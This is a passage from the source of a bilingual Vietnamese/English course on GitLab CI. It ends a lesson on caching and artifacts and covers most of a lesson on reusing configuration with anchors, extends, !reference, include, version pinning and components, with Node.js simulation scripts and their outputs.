<div class="kv"><span class="k">Cache key (khoá cache)</span><span class="v">Nhãn của ngăn cache; cùng nhãn thì dùng chung.</span></div>
<div class="kv"><span class="k">Lockfile (tệp khoá phiên bản)</span><span class="v">Ghi chính xác phiên bản từng thư viện, ví dụ <code>package-lock.json</code>.</span></div>
<div class="kv"><span class="k">expire_in (hạn giữ)</span><span class="v">Sau bao lâu artifact được phép xoá.</span></div>
<div class="kv"><span class="k">JUnit report (báo cáo test dạng JUnit)</span><span class="v">Tệp XML để GitLab hiện từng test.</span></div>
<div class="kv"><span class="k">queued_duration (thời gian xếp hàng)</span><span class="v">Số giây job chờ trước khi được chạy.</span></div>
<div class="kv"><span class="k">Cache poisoning (đầu độc cache)</span><span class="v">Nhét tệp độc vào cache để job khác dùng.</span></div>
</div>

<h3>📌 Tóm tắt</h3>
<ul>
<li>Xoá đi chỉ chậm thì dùng <code>cache</code>; xoá đi là hỏng thì dùng <code>artifacts</code>.</li>
<li>Với Node, cache <code>.npm/</code> theo khoá <code>package-lock.json</code>; <code>npm ci</code> luôn xoá <code>node_modules</code>.</li>
<li>Cache nằm trên runner nên đổi runner có thể trượt; artifact nằm trên GitLab nhưng có hạn.</li>
<li>Báo cáo JUnit chỉ hiển thị; mã thoát mới quyết định job xanh hay đỏ.</li>
<li>Đo thời gian xếp hàng và thời gian chạy trước khi chọn cách chữa.</li>
<li>Job phát hành đừng tin cache chung, và đừng để bí mật lọt vào artifact.</li>
</ul>

<a class="link-card" href="https://docs.gitlab.com/ci/caching/" target="_blank" rel="noopener">
  <span class="lc-ico">🗄️</span>
  <span class="lc-body"><span class="lc-title">GitLab — Caching in CI/CD</span><span class="lc-sub">So cache với artifact, nơi cache được cất, khoá dự phòng, tách theo nhánh bảo vệ.</span></span>
</a>
<a class="link-card" href="https://docs.gitlab.com/ci/jobs/job_artifacts/" target="_blank" rel="noopener">
  <span class="lc-ico">📦</span>
  <span class="lc-body"><span class="lc-title">GitLab — Job artifacts</span><span class="lc-sub">Tạo, tải, hạn giữ và quyền truy cập artifact.</span></span>
</a>
<a class="link-card" href="https://docs.gitlab.com/ci/testing/unit_test_reports/" target="_blank" rel="noopener">
  <span class="lc-ico">✅</span>
  <span class="lc-body"><span class="lc-title">GitLab — Unit test reports</span><span class="lc-sub">artifacts:reports:junit, tab Tests và các giới hạn.</span></span>
</a>
<a class="link-card" href="https://docs.gitlab.com/api/jobs/" target="_blank" rel="noopener">
  <span class="lc-ico">⏱️</span>
  <span class="lc-body"><span class="lc-title">GitLab — Jobs API</span><span class="lc-sub">Các trường duration, queued_duration của từng job.</span></span>
</a>
<a class="link-card" href="https://docs.npmjs.com/cli/v11/commands/npm-ci" target="_blank" rel="noopener">
  <span class="lc-ico">📜</span>
  <span class="lc-body"><span class="lc-title">npm — npm ci</span><span class="lc-sub">Vì sao nó xoá node_modules và không sửa lockfile.</span></span>
</a>
<a class="link-card" href="https://blog.pypi.org/posts/2024-12-11-ultralytics-attack-analysis/" target="_blank" rel="noopener">
  <span class="lc-ico">🕵️</span>
  <span class="lc-body"><span class="lc-title">PyPI — Phân tích vụ Ultralytics</span><span class="lc-sub">Chuỗi tấn công qua workflow và cache lúc build, kèm khuyến nghị.</span></span>
</a>
</div>
`,
    },
    {
      title: "7.3 — include, extends, anchors, templates and CI/CD components|||7.3 — include, extends, anchor, template và CI/CD component",
      slug: "jgc-7-3-tai-su-dung",
      type: "LESSON",
      isFreePreview: true,
      description: "Dùng lại cấu hình GitLab CI giữa nhiều project: anchor, extends, !reference, include, component; ghim phiên bản và đọc ra mỗi dòng của job đến từ đâu.",
      content: `${SL('jgc-07-3')}
<div class="ml-en">
<span class="eyebrow">Chapter 7 · Lesson 7.3 · reusing CI configuration</span>
<h2>Write it once for many projects — but know where each job comes from and which version you are running</h2>
<p class="lead">This lesson answers: how do ten repositories avoid hand-copying the same <code>.gitlab-ci.yml</code> block, when to pick anchors, <code>extends</code>, <code>!reference</code>, <code>include</code> or a component, and how to pin versions so the pipeline does not change by itself on Monday morning. Afterwards you can read a pipeline that pulls configuration from several places and say where every line comes from.</p>

<p>A first-week internship scene: the <code>test</code> job is red. You open <code>.gitlab-ci.yml</code>; it has ten lines and no job called <code>test</code>. That job lives in another repository, owned by another team, and is pulled in with <code>include</code>. Without knowing the mechanism you do not know which file to open.</p>

<div class="callout ok"><p>↪ Already covered in <a href="/courses/github-actions/learn?lessonSlug=ga-12-1-reusable-workflow">GitHub Actions 12.1 — reusable workflows</a>: extract the shared part, declare inputs, pin a version. On GitHub a called workflow is a separate job. GitLab instead <em>merges configuration text</em> into one pipeline and only then runs it. And <a href="/courses/github-actions/learn?lessonSlug=ga-12-4-mau-cho-to-chuc">12.4</a> showed that GitHub Actions rejects the YAML merge key <code>&lt;&lt;</code>; GitLab accepts it, and that is where a trap sits.</p></div>

<p>You need: the <code>jgc-lab</code> folder with <code>js-yaml</code> installed, the <code>labflow</code> project and the runner tagged <code>jgc-lab</code> from <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-0-1-lab">lesson 0.1</a>; Node 22 or newer; jobs and <code>default</code> (<a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-6-2-gitlab-ci-yml">lesson 6.2</a>), <code>rules</code> (<a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-6-4-rules">lesson 6.4</a>). Create <code>jgc-lab/b73</code>; all files of this lesson sit side by side in it.</p>

<h3>An analogy: the company's shared procedure handbook</h3>
<p>Each project has its own work plan (<code>.gitlab-ci.yml</code>). The company has a shared handbook: "this is how we test, this is how we build".</p>
<ul>
<li><strong>Anchor</strong> (a YAML bookmark): you mark a passage and write "copy the passage above here". It only works on the same sheet of paper.</li>
<li><strong><code>extends</code></strong> (inheritance): "follow template A, except these items change as follows".</li>
<li><strong><code>!reference</code></strong>: "take exactly item 3 of template A and paste it into the middle of my list".</li>
<li><strong><code>include</code></strong>: clip a few pages of the company handbook onto your own plan.</li>
<li><strong>Component</strong> (packaged configuration): a versioned form with blanks you must fill in.</li>
</ul>
<div class="lz-flow">
<div class="lz-step"><span class="lz-k">Step 1</span><span class="lz-t">parse each YAML file</span><span class="lz-d">Anchors and aliases are resolved here, within a single file.</span></div>
<div class="lz-step"><span class="lz-k">Step 2</span><span class="lz-t">merge includes</span><span class="lz-d">Included files merge in declared order; the main file merges last.</span></div>
<div class="lz-step"><span class="lz-k">Step 3</span><span class="lz-t">resolve extends, !reference</span><span class="lz-d">All files are together now, so cross-file pointers work.</span></div>
<div class="lz-step"><span class="lz-k">Step 4</span><span class="lz-t">snapshot the configuration</span><span class="lz-d">GitLab stores the merged result when the pipeline is created.</span></div>
<div class="lz-step"><span class="lz-k">Step 5</span><span class="lz-t">a runner takes the job</span><span class="lz-d">The runner sees only the finished job, not which file it came from.</span></div>
</div>

<h3>extends vs YAML anchors: they look alike and merge differently</h3>
<p>Save as <code>neo.gitlab-ci.yml</code>. A name starting with a dot (<code>.chung</code>, "shared") is a <strong>hidden job</strong>: it never runs, it is only a mould.</p>
<pre><code class="language-yaml">.chung: &amp;chung
  image: node:22
  variables:
    NODE_ENV: test
    TZ: Asia/Ho_Chi_Minh
  before_script:
    - npm ci

test-neo:
  &lt;&lt;: *chung
  variables:
    DB_HOST: postgres
  script:
    - npm test

test-extends:
  extends: .chung
  variables:
    DB_HOST: postgres
  script:
    - npm test

lint-thieu:
  extends: .chung
  before_script:
    - node --version
  script:
    - node --check src/server.mjs

lint-du:
  extends: .chung
  before_script:
    - !reference [.chung, before_script]
    - node --version
  script:
    - node --check src/server.mjs</code></pre>
<p>Three symbols: <code>&amp;chung</code> labels a block; <code>*chung</code> calls it back; <code>&lt;&lt;:</code> means "mix that block's keys into the map being written" (a map is a set of key: value pairs).</p>
<p>The authoring machine has no GitLab, so the lesson uses a small simulation written in Node. It parses with <code>js-yaml</code> (a real YAML library) and then applies the merge rules from the documentation. Its messages are in Vietnamese. Save as <code>mo-phong.mjs</code>:</p>
<pre><code class="language-javascript">// A small SIMULATION of how GitLab assembles configuration. Not GitLab code.
import yaml from 'js-yaml';

class ThamChieu { constructor(duong) { this.duong = duong; } }
const the = new yaml.Type('!reference', { kind: 'sequence', construct: (d) =&gt; new ThamChieu(d) });
const schema = yaml.DEFAULT_SCHEMA.extend([the]);
export const doc = (chu) =&gt; yaml.load(chu, { schema });

const laMap = (v) =&gt; v?.constructor === Object;
// deep merge: if both sides are maps keep merging; otherwise (arrays, strings) the later REPLACES
export function gop(a, b) {
  if (!laMap(a) || !laMap(b)) return b;
  const kq = { ...a };
  for (const [k, v] of Object.entries(b)) kq[k] = k in a ? gop(a[k], v) : v;
  return kq;
}

export function moExtends(cauHinh, ten, sau = 0) {
  if (sau &gt; 11) throw new Error('extends quá 11 tầng');
  const { extends: cha = [], ...rieng } = cauHinh[ten];
  const nen = [cha].flat().reduce((t, c) =&gt; gop(t, moExtends(cauHinh, c, sau + 1)), {});
  return gop(nen, rieng);
}

export function moThamChieu(cauHinh, v) {
  if (v instanceof ThamChieu) return moThamChieu(cauHinh, v.duong.reduce((o, k) =&gt; o[k], cauHinh));
  if (Array.isArray(v)) return v.flatMap((x) =&gt; moThamChieu(cauHinh, x));
  if (laMap(v)) return Object.fromEntries(Object.entries(v).map(([k, x]) =&gt; [k, moThamChieu(cauHinh, x)]));
  return v;
}

const TOAN_CUC = ['include', 'stages', 'default', 'variables', 'workflow'];
// return the runnable jobs (no hidden ones) with extends, !reference and default applied
export function jobCuoi(cauHinh) {
  const ten = Object.keys(cauHinh).filter((t) =&gt; !TOAN_CUC.includes(t) &amp;&amp; !t.startsWith('.'));
  return Object.fromEntries(ten.map((t) =&gt; {
    const job = moThamChieu(cauHinh, moExtends(cauHinh, t));
    for (const [k, v] of Object.entries(cauHinh.default ?? {})) job[k] ??= v;
    return [t, job];
  }));
}

// included files merge in declared order; the main file merges LAST so it wins
export function ghepInclude(tepChinh, lay) {
  const { include = [], ...chinh } = tepChinh;
  const nen = include.reduce((t, muc) =&gt; gop(t, ghepInclude(doc(lay(muc)), lay)), {});
  return gop(nen, chinh);
}</code></pre>
<p>The simulation skips a lot of real GitLab: key validation, <code>rules</code> evaluation, variables, permissions, file-count limits. It answers one question: "after merging, what is left in the job". Now save <code>01-anchor-extends.mjs</code> and run <code>node 01-anchor-extends.mjs</code>:</p>
<pre><code class="language-javascript">import fs from 'node:fs';
import { doc, jobCuoi } from './mo-phong.mjs';

const cauHinh = doc(fs.readFileSync(new URL('neo.gitlab-ci.yml', import.meta.url), 'utf8'));
console.log('MÔ PHỎNG (không phải GitLab thật) — quy tắc theo docs.gitlab.com/ci/yaml/yaml_optimization');
for (const [ten, job] of Object.entries(jobCuoi(cauHinh))) {
  console.log(&#96;&#92;n&#36;{ten}&#96;);
  console.log('  variables    :', Object.keys(job.variables).join(', '));
  console.log('  before_script:', job.before_script.join(' ; '));
}</code></pre>
<div class="out">MÔ PHỎNG (không phải GitLab thật) — quy tắc theo docs.gitlab.com/ci/yaml/yaml_optimization

test-neo
  variables    : DB_HOST
  before_script: npm ci

test-extends
  variables    : NODE_ENV, TZ, DB_HOST
  before_script: npm ci

lint-thieu
  variables    : NODE_ENV, TZ
  before_script: node --version

lint-du
  variables    : NODE_ENV, TZ
  before_script: npm ci ; node --version</div>
<p>The first two jobs are written almost identically and end up very differently:</p>
<ul>
<li><code>test-neo</code> <strong>loses</strong> <code>NODE_ENV</code> and <code>TZ</code>. The merge key <code>&lt;&lt;</code> mixes one level only: redeclare <code>variables</code> and the whole old map is replaced.</li>
<li><code>test-extends</code> keeps all three variables. <code>extends</code> does a <strong>deep merge</strong>: maps nested in maps are merged key by key.</li>
<li><code>lint-thieu</code> ("incomplete") loses <code>npm ci</code>. Arrays (lists) such as <code>script</code>, <code>before_script</code>, <code>rules</code> are <strong>never concatenated</strong>, only replaced.</li>
<li><code>lint-du</code> ("complete") uses <code>!reference [.chung, before_script]</code> to insert the mould's list into the middle of its own.</li>
</ul>
<table>
<thead><tr><th>Question</th><th>anchor + <code>&lt;&lt;</code></th><th><code>extends</code></th><th><code>!reference</code></th></tr></thead>
<tbody>
<tr><td>Who understands it</td><td>The YAML parser</td><td>GitLab</td><td>GitLab (a custom tag)</td></tr>
<tr><td>Nested maps</td><td>Whole map replaced</td><td>Deep merge</td><td>Takes exactly the part pointed at</td></tr>
<tr><td>Arrays</td><td>Replaced; a whole block can be inserted with <code>*name</code></td><td>Replaced</td><td>Inserted into the middle of a list</td></tr>
<tr><td>Across included files</td><td><strong>No</strong></td><td>Yes</td><td>Yes</td></tr>
</tbody>
</table>
<p><code>extends</code> also takes a list, for example <code>extends: [.node, .with-postgres]</code>: on duplicate keys the <strong>later</strong> mould wins, and your job beats them all. To drop an inherited key entirely, assign <code>null</code> (writing <code>variables: {}</code> keeps the mould's variables). The documentation allows up to 11 levels but advises no more than 3.</p>

<h3>Step by step 1: why anchors do not cross files</h3>
<p>Save <code>02-qua-tep.mjs</code>. It writes a "template file" with an anchor and tries to use it from another file in two ways:</p>
<pre><code class="language-javascript">import { doc, ghepInclude, jobCuoi } from './mo-phong.mjs';

const tepMau = '.chung: &amp;chung&#92;n  before_script: [npm ci]&#92;n';
const dungNeo = 'include: [{ local: /mau.yml }]&#92;ntest:&#92;n  &lt;&lt;: *chung&#92;n  script: [npm test]&#92;n';
const dungExtends = 'include: [{ local: /mau.yml }]&#92;ntest:&#92;n  extends: .chung&#92;n  script: [npm test]&#92;n';

try {
  doc(dungNeo);
} catch (e) {
  console.log('js-yaml thật, đọc tệp dùng *chung:', e.reason);
}
console.log('MÔ PHỎNG (không phải GitLab thật) — include rồi extends:');
console.log(jobCuoi(ghepInclude(doc(dungExtends), () =&gt; tepMau)).test);</code></pre>
<div class="out">js-yaml thật, đọc tệp dùng *chung: unidentified alias "chung"
MÔ PHỎNG (không phải GitLab thật) — include rồi extends:
{ before_script: [ 'npm ci' ], script: [ 'npm test' ] }</div>
<p>The first error line is a real <code>js-yaml</code> error: the alias <code>*chung</code> has no matching label in this file. GitLab words its error differently, but the reason is the same: the documentation says anchors are valid only in the file that defines them. To reuse across files use <code>extends</code> or <code>!reference</code>.</p>

<h3>include: one CI file shared by many projects</h3>
<p>The company creates a separate project, say <code>ci-templates</code>, holding the shared part. Each application project pulls it in. There are five sources:</p>
<table>
<thead><tr><th>Kind</th><th>Where it comes from</th><th>Pinned by</th></tr></thead>
<tbody>
<tr><td><code>include:local</code></td><td>A file in the same repository and branch</td><td>Follows your commit</td></tr>
<tr><td><code>include:project</code> + <code>file</code></td><td>Another project on the same GitLab</td><td><code>ref</code>: SHA, tag or branch</td></tr>
<tr><td><code>include:remote</code></td><td>A public URL</td><td><code>integrity</code> (content hash)</td></tr>
<tr><td><code>include:template</code></td><td>Templates shipped with GitLab</td><td>No <code>ref</code>; follows the running GitLab version</td></tr>
<tr><td><code>include:component</code></td><td>A component project</td><td><code>@version</code> in the address</td></tr>
</tbody>
</table>
<div class="lz-map">
<div class="lz-node"><span class="lz-badge">1</span><div class="lz-nbody"><div class="lz-ntitle">project ci-templates · mau-node.yml</div><div class="lz-nsub">The shared part, owned by a person or team; released with tag v1.0.0.</div></div></div>
<div class="lz-node"><span class="lz-badge">2</span><div class="lz-nbody"><div class="lz-ntitle">project labflow · build.yml</div><div class="lz-nsub">The application's own part, pulled with include:local.</div></div></div>
<div class="lz-node"><span class="lz-badge">3</span><div class="lz-nbody"><div class="lz-ntitle">project labflow · .gitlab-ci.yml</div><div class="lz-nsub">Pulls 1 and 2, then overrides a few keys. Merged last.</div></div></div>
<div class="lz-node"><span class="lz-badge">4</span><div class="lz-nbody"><div class="lz-ntitle">the labflow pipeline</div><div class="lz-nsub">Runs the merged result, with labflow's runner and variables.</div></div></div>
</div>
<p>LabFlow's shared part, saved as <code>mau-node.yml</code> ("node template"; on real GitLab it lives in <code>ci-templates</code>):</p>
<pre><code class="language-yaml">stages: [test, build]

default:
  image: node:22
  tags: [jgc-lab]

.node:
  variables:
    NODE_ENV: test
  before_script:
    - npm ci

test:
  extends: .node
  stage: test
  script:
    - npm test
  rules:
    - if: $CI_PIPELINE_SOURCE == "merge_request_event"
    - if: $CI_COMMIT_BRANCH == $CI_DEFAULT_BRANCH</code></pre>
<p>A build job kept inside the application repository, saved as <code>build.yml</code>:</p>
<pre><code class="language-yaml">build:
  extends: .node
  stage: build
  script:
    - mkdir -p dist
    - cp -r src package.json package-lock.json dist/
  artifacts:
    paths: [dist/]
    expire_in: 1 day</code></pre>
<p>The main file of the <code>labflow</code> project, saved as <code>chinh.gitlab-ci.yml</code> ("main"; on real GitLab it is named <code>.gitlab-ci.yml</code>; replace <code>nhom-cua-ban</code> with your group or user name):</p>
<pre><code class="language-yaml">include:
  - project: nhom-cua-ban/ci-templates
    ref: v1.0.0
    file: /mau-node.yml
  - local: /build.yml

test:
  variables:
    TZ: Asia/Ho_Chi_Minh
  rules:
    - if: $CI_COMMIT_BRANCH

lint:
  extends: .node
  stage: test
  before_script:
    - !reference [.node, before_script]
    - node --version
  script:
    - node --check src/server.mjs</code></pre>
<p>Note that the main file declares <code>test</code> again with only two keys. It is not a second job. <strong>Same name means merged into one</strong>. Save <code>03-gop.mjs</code> and run it:</p>
<pre><code class="language-javascript">import fs from 'node:fs';
import { doc, ghepInclude, jobCuoi } from './mo-phong.mjs';

const mo = (t) =&gt; fs.readFileSync(new URL(&#96;.&#36;{t}&#96;, import.meta.url), 'utf8');
const lay = (muc) =&gt; mo(muc.file ?? muc.local); // here the "other project" is just a file next to us
const jobs = jobCuoi(ghepInclude(doc(mo('/chinh.gitlab-ci.yml')), lay));

console.log('MÔ PHỎNG (không phải GitLab thật) — quy tắc theo docs.gitlab.com/ci/yaml/includes');
console.log('job sẽ có:', Object.keys(jobs).join(', '));
console.log('&#92;ntest =', JSON.stringify(jobs.test, null, 2));
console.log('&#92;nlint.before_script   =', JSON.stringify(jobs.lint.before_script));
console.log('build.before_script  =', JSON.stringify(jobs.build.before_script));</code></pre>
<div class="out">MÔ PHỎNG (không phải GitLab thật) — quy tắc theo docs.gitlab.com/ci/yaml/includes
job sẽ có: test, build, lint

test = {
  "variables": {
    "NODE_ENV": "test",
    "TZ": "Asia/Ho_Chi_Minh"
  },
  "before_script": [
    "npm ci"
  ],
  "stage": "test",
  "script": [
    "npm test"
  ],
  "rules": [
    {
      "if": "$CI_COMMIT_BRANCH"
    }
  ],
  "image": "node:22",
  "tags": [
    "jgc-lab"
  ]
}

lint.before_script   = ["npm ci","node --version"]
build.before_script  = ["npm ci"]</div>
<p>Reading the result:</p>
<ul>
<li><code>variables</code> merged: <code>NODE_ENV</code> from the template, <code>TZ</code> from the main file.</li>
<li><code>rules</code> was <strong>replaced entirely</strong>. The template's two rules are gone, including the one for merge requests.</li>
<li><code>build</code>, in another file, can still <code>extends: .node</code>, because merging happens before resolving.</li>
</ul>
<div class="pitfall co-tieu-de"><p><strong>Trap — "I only added one rule to the template's job".</strong> Declaring <code>rules</code> (or <code>script</code>) on a same-named job replaces the whole array. In the example above, merge request pipelines no longer get the <code>test</code> job the way the template authors intended, and no error tells you. Avoid it: copy every rule you need to keep, or ask the template owners to put the rules in a hidden job that you combine with <code>!reference</code>; then read the merged configuration before merging. The second option looks like this:</p>
<pre><code class="language-yaml"><span class="tok-comment"># in the template file: the rules live in a hidden job (the template test job points here too)</span>
.luat-test:
  rules:
    - if: $CI_PIPELINE_SOURCE == "merge_request_event"
    - if: $CI_COMMIT_BRANCH == $CI_DEFAULT_BRANCH

test:
  rules:
    - !reference [.luat-test, rules]   <span class="tok-comment"># in .gitlab-ci.yml: insert the two template rules</span>
    - if: $CI_COMMIT_BRANCH            <span class="tok-comment"># then add your own rule</span></code></pre>
<p>After assembly, <code>test</code> has <strong>three rules</strong> in exactly that order: two from the template, one of yours. GitLab checks them top to bottom and stops at the first match. When the template owners change <code>.luat-test</code>, you get the change once you use the new version. Note that a <code>$CI_COMMIT_BRANCH</code> rule next to a merge request rule can run <code>test</code> in both pipelines (branch and merge request) while the branch has an open merge request. (This snippet needs GitLab; it is not real run output.)</p>
</div>
<div class="lz-stack">
<div class="lz-layer"><span class="lz-k">1 · strongest</span><span class="lz-v">A key written on the job in <code>.gitlab-ci.yml</code></span></div>
<div class="lz-layer"><span class="lz-k">2</span><span class="lz-v">The same job in an include declared LATER</span></div>
<div class="lz-layer"><span class="lz-k">3</span><span class="lz-v">The same job in an include declared EARLIER</span></div>
<div class="lz-layer"><span class="lz-k">4</span><span class="lz-v">Moulds pulled through <code>extends</code> (a later mould beats an earlier one)</span></div>
<div class="lz-layer"><span class="lz-k">5 · weakest</span><span class="lz-v"><code>default</code>: only fills keys the job does not have</span></div>
</div>
<p>The position of the <code>include</code> line in the file changes nothing: included files are always read first and the main file merges after them. Documented limits: by default at most 150 includes per pipeline, nested ones counted; at most 30 seconds to resolve all files; inside <code>include</code> you cannot use variables from the file's or a job's <code>variables</code>.</p>
<p>You do not always need every template file. <code>include:rules</code> puts a condition on <em>a whole include entry</em>: if it is true the file is merged, if false it is as if that entry were not there, and the jobs in the file do not appear in the pipeline. For example, pull in the deployment part only when the pipeline runs for the <code>main</code> branch:</p>
<pre><code class="language-yaml">include:
  - local: /deploy.yml
    rules:
      - if: $CI_COMMIT_BRANCH == "main"</code></pre>
<p>(Not run in this lesson — it needs GitLab; <code>deploy.yml</code> is a hypothetical file, and the simulation does not handle <code>rules</code> either.) You can use <code>rules:if</code>, <code>rules:exists</code> and <code>rules:changes</code> here, with <strong>only some variables</strong>: includes are evaluated before jobs exist, so variables declared under <code>variables</code> in the file or in a job cannot be used; see the list under "Use variables with include" in the documentation.</p>
<p><strong>What if</strong> your mentor can run the pipeline but you get <code>not found or access denied</code>? For a private project, GitLab reads included files with the permissions of <em>the user running the pipeline</em>, who needs at least the Reporter role in the template project. Request access; do not copy the template into your repository.</p>

<h3>Pinning the template version: a tag can move, a SHA cannot</h3>
<p>Without <code>ref</code>, GitLab takes the template project's <code>HEAD</code>, the newest version of its default branch. The template team edits one line and your pipeline changes although your repository has no commit. Save <code>04-ghim.mjs</code>; it uses real <code>git</code> on a temporary repository and deletes it afterwards:</p>
<pre><code class="language-javascript">// REAL git on a temporary repository; the "pipeline" part is SIMULATED.
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import crypto from 'node:crypto';
import { execFileSync } from 'node:child_process';

const kho = fs.mkdtempSync(path.join(os.tmpdir(), 'ci-templates-'));
const env = { ...process.env, GIT_CONFIG_GLOBAL: '/dev/null', GIT_CONFIG_NOSYSTEM: '1',
  GIT_AUTHOR_NAME: 'lab', GIT_AUTHOR_EMAIL: 'lab@example.invalid',
  GIT_COMMITTER_NAME: 'lab', GIT_COMMITTER_EMAIL: 'lab@example.invalid' };
const git = (...a) =&gt; execFileSync('git', a, { cwd: kho, env, encoding: 'utf8' }).trim();
const ghi = (lenh) =&gt; {
  fs.writeFileSync(path.join(kho, 'node.yml'), &#96;test:&#92;n  script: [&#36;{lenh}]&#92;n&#96;);
  git('add', 'node.yml');
  git('commit', '-qm', lenh);
  return git('rev-parse', 'HEAD');
};
const doc = (ref) =&gt; git('show', &#96;&#36;{ref}:node.yml&#96;);
const lenhCua = (ref) =&gt; doc(ref).match(/&#92;[(.*)&#92;]/)[1];
const bang = (sha) =&gt; {
  for (const [ten, ref] of [['ref: main  ', 'main'], ['ref: v1.0.0', 'v1.0.0'], ['ref: &lt;SHA&gt; ', sha]])
    console.log(&#96;  &#36;{ten} -&gt; &#36;{lenhCua(ref)}&#96;);
};
const toanVen = (chu) =&gt; 'sha256-' + crypto.createHash('sha256').update(chu).digest('base64');

try {
  git('init', '-q', '-b', 'main');
  const a = ghi('npm test');
  git('tag', 'v1.0.0');
  const bamCu = toanVen(doc(a));
  console.log(&#96;commit A = &#36;{a.slice(0, 8)}, gắn tag v1.0.0&#96;);
  const anhChup = lenhCua('main'); // pipeline #1 is created now

  const b = ghi('npm run test:moi');
  console.log(&#96;commit B = &#36;{b.slice(0, 8)} đẩy lên main&#96;);
  bang(a);
  console.log('MÔ PHỎNG pipeline dùng ref: main');
  console.log(&#96;  chạy lại MỘT JOB của pipeline #1 -&gt; &#36;{anhChup}&#96;);
  console.log(&#96;  tạo pipeline MỚI                 -&gt; &#36;{lenhCua('main')}&#96;);

  git('tag', '-f', 'v1.0.0', b);
  console.log('Ai đó chạy: git tag -f v1.0.0 (dời tag sang B)');
  bang(a);

  console.log('integrity của bản A:', bamCu);
  console.log('integrity của bản B:', toanVen(doc(b)));
  console.log('khớp?', bamCu === toanVen(doc(b)));
} finally {
  fs.rmSync(kho, { recursive: true, force: true });
}</code></pre>
<div class="out">commit A = 1194d7a7, gắn tag v1.0.0
commit B = 041d837a đẩy lên main
  ref: main   -&gt; npm run test:moi
  ref: v1.0.0 -&gt; npm test
  ref: &lt;SHA&gt;  -&gt; npm test
MÔ PHỎNG pipeline dùng ref: main
  chạy lại MỘT JOB của pipeline #1 -&gt; npm test
  tạo pipeline MỚI                 -&gt; npm run test:moi
Ai đó chạy: git tag -f v1.0.0 (dời tag sang B)
  ref: main   -&gt; npm run test:moi
  ref: v1.0.0 -&gt; npm run test:moi
  ref: &lt;SHA&gt;  -&gt; npm test
integrity của bản A: sha256-KrhCBg/3tqVOnh1jxUlOH9+ZgSRvTJ/6BePubfF2PNY=
integrity của bản B: sha256-S7Qbdq0Lgi4PHMBXNzgEC4qh9N+hUcEvshQyPH4afsU=
khớp? false</div>
<p>(The SHAs and hashes are from one run on the authoring machine; your SHAs will differ.) Three conclusions:</p>
<ul>
<li><code>ref: main</code> follows every new commit.</li>
<li>A tag stands still <em>until someone moves it</em>. The content behind a SHA (the commit identifier, write all 40 characters) cannot be changed.</li>
<li>Per the documentation, <strong>retrying one job</strong> does not fetch includes again: the whole pipeline uses the snapshot taken at creation. <strong>Running a new pipeline</strong> fetches again. That is the simulated part in the middle of the output.</li>
</ul>
<table>
<thead><tr><th>Pinning style</th><th>Gain</th><th>Cost</th></tr></thead>
<tbody>
<tr><td>40-character SHA</td><td>Most stable</td><td>Hard to read; you open upgrade merge requests yourself</td></tr>
<tr><td>Protected tag, written fully as <code>refs/tags/v1.0.0</code></td><td>Readable at a glance</td><td>Safe only if the template project blocks moving or deleting tags</td></tr>
<tr><td>Branch <code>main</code></td><td>Fixes arrive automatically</td><td>So do breakages</td></tr>
</tbody>
</table>
<p>A short <code>v1.0.0</code> can match both a branch and a tag; GitLab then takes the tag. The documentation advises writing <code>refs/heads/…</code> or <code>refs/tags/…</code> to avoid ambiguity. With <code>include:remote</code>, add <code>integrity</code>: if the downloaded content does not match the hash, the pipeline fails instead of running unknown content.</p>
<pre><code class="language-yaml">include:
  - project: nhom-cua-ban/ci-templates
    ref: refs/tags/v1.0.0
    file: /mau-node.yml
  - remote: https://ci.example.com/mau-node.yml
    integrity: "sha256-KrhCBg/3tqVOnh1jxUlOH9+ZgSRvTJ/6BePubfF2PNY="</code></pre>
<p>(Not run in this lesson — it needs GitLab; <code>ci.example.com</code> is a fake address and the hash only shows the format. Compute yours with <code>openssl dgst -sha256 -binary tep.yml | openssl base64</code> and prefix <code>sha256-</code>.)</p>

<h3>CI/CD components: a versioned form with blanks</h3>
<p>A plain <code>include</code> pulls a whole file, and to change something you override by key name, so you must know the template's insides. A <strong>component</strong> turns this around: its author declares the <strong>inputs</strong> (parameters) you may pass. A component project has a <code>templates/</code> directory (each component is <code>templates/name.yml</code> or <code>templates/name/template.yml</code>) and a <code>README.md</code>. Save as <code>node-test.yml</code> (on GitLab: <code>templates/node-test.yml</code>):</p>
<pre><code class="language-yaml">spec:
  inputs:
    stage:
      default: test
    node:
      options: ["22", "24"]
      default: "22"
    lenh:
      description: Lệnh chạy test
---
"test-node-$[[ inputs.node ]]":
  stage: $[[ inputs.stage ]]
  image: node:$[[ inputs.node ]]
  script:
    - npm ci
    - $[[ inputs.lenh ]]</code></pre>
<p>The part above <code>---</code> is the declaration (<code>spec</code>). An input such as <code>$[[ inputs.node ]]</code> is substituted <strong>while GitLab assembles the configuration</strong>; a CI variable <code>$NAME</code> in <code>script</code> is expanded by the shell <strong>while the job runs</strong> (some places, such as <code>rules</code> and <code>include</code>, read variables already at pipeline creation). An input without <code>default</code> is mandatory; <code>options</code> restricts values. The job name carries the Node version so that including it twice does not overwrite. The consumer side:</p>
<pre><code class="language-yaml">include:
  - component: $CI_SERVER_FQDN/nhom-cua-ban/ci-components/node-test@1.0.0
    inputs:
      lenh: npm test
  - component: $CI_SERVER_FQDN/nhom-cua-ban/ci-components/node-test@1.0.0
    inputs:
      node: "24"
      lenh: npm test</code></pre>
<p><code>$CI_SERVER_FQDN</code> is a predefined variable holding the GitLab host name; you can only use components from the same GitLab instance. Save <code>06-component.mjs</code> to try four sets of inputs:</p>
<pre><code class="language-javascript">import fs from 'node:fs';
import yaml from 'js-yaml';

const [dau, than] = fs.readFileSync(new URL('node-test.yml', import.meta.url), 'utf8').split(/^---$/m);
const { inputs } = yaml.load(dau).spec;

function dung(truyen) {
  const gia = {};
  for (const [ten, luat] of Object.entries(inputs)) {
    const v = truyen[ten] ?? luat?.default;
    if (v === undefined) throw new Error(&#96;thiếu input bắt buộc "&#36;{ten}"&#96;);
    if (luat?.options &amp;&amp; !luat.options.includes(v)) throw new Error(&#96;input "&#36;{ten}" = "&#36;{v}" không nằm trong options&#96;);
    gia[ten] = v;
  }
  for (const ten of Object.keys(truyen)) if (!(ten in inputs)) throw new Error(&#96;input lạ "&#36;{ten}"&#96;);
  return yaml.load(than.replace(/&#92;$&#92;[&#92;[&#92;s*inputs&#92;.([&#92;w-]+)&#92;s*&#92;]&#92;]/g, (_, ten) =&gt; gia[ten]));
}

